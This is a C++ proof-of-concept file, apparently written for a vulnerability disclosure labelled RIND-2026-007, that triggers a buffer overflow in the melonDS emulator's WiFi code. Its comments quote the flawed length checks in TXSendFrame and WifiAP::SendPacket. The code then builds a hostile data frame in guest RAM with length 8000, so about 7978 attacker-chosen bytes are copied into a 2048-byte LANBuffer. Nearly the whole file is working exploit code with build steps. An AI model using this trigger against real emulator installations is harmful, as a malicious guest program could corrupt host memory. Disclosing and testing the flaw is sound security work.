// PoC: RIND-2026-007 — guest-controlled TX frame length -> ~6 KB overflow of
// WifiAP::LANBuffer[2048].
//
// Wifi::TXSendFrame (src/Wifi.cpp:642-646) caps the TX length only against
// the WiFi RAM bounds:
//
//     int len = slot->Length;                          // guest-controlled (& 0x3FFF)
//     if ((slot->Addr + len) > 0x1FF4) len = 0x1FF4 - slot->Addr;
//     memcpy(TXBuffer, &RAM[slot->Addr], 12+len);
//     ...
//     if (!IsMP) WifiAP->SendPacket(TXBuffer, 12+len);  // line 660
//
// WifiAP::SendPacket (src/WifiAP.cpp:297-302), data-frame branch:
//
//     int lan_len = (len - 30 - 4) + 14;               // up to ~8172
//     memcpy(&LANBuffer[14], &data[32], lan_len - 14); // LANBuffer is u8[2048]!
//
// A guest data frame with slot->Length = 8000 and the LLC/SNAP magic makes
// SendPacket copy 7978 guest-controlled bytes into the 2048-byte LANBuffer.
//
// This PoC drives the real TXSendFrame/WifiAP::SendPacket from libcore.a
// with a frame built in the emulator's own guest RAM.
//
// Build (from the repository root):
//   clang++ -std=c++17 -pthread -fsanitize=address,undefined \
//     -DJIT_ENABLED -DOGLRENDERER_ENABLED -DGDBSTUB_ENABLED -I melonDS/src \
//     poc/poc_txlan.cpp poc/platform_shim.cpp \
//     build-asan/src/libcore.a build-asan/src/teakra/src/libteakra.a \
//     -o poc_txlan

#define private public
#include "NDS.h"
#include "WifiAP.h"
#undef private

#include <cstdio>
#include <cstring>

using namespace melonDS;

int main()
{
    NDS* nds = new NDS();
    auto& wifi = nds->Wifi;

    // conditions WifiAP::SendPacket checks:
    wifi.CurChannel = 6;                    // TXBuffer[9] == APChannel (6)
    wifi.IsMP = false;                      // so TXSendFrame goes to WifiAP
    wifi.WifiAP->ClientStatus = 2;          // "associated"

    // hostile TX frame, built entirely in guest RAM:
    memset(wifi.RAM, 0x42, sizeof(wifi.RAM));       // attacker payload filler
    wifi.RAM[4] = 0;                                // noseqno = 0
    *(u16*)&wifi.RAM[0xC] = 0x0108;                 // framectl: data frame, fromDS
    *(u32*)&wifi.RAM[36] = 0x0003AAAA;              // LLC/SNAP magic (data[24])
    *(u16*)&wifi.RAM[40] = 0x0000;                  // (data[28])

    Wifi::TXSlot slot {};
    slot.Addr = 0;
    slot.Length = 8000;                             // valid range: 0x3FFF

    printf("poc_txlan: TXSendFrame with guest Length=%u -> WifiAP::SendPacket\n",
           slot.Length);
    wifi.TXSendFrame(&slot, 0);

    printf("no crash -- not vulnerable\n");
    return 0;
}
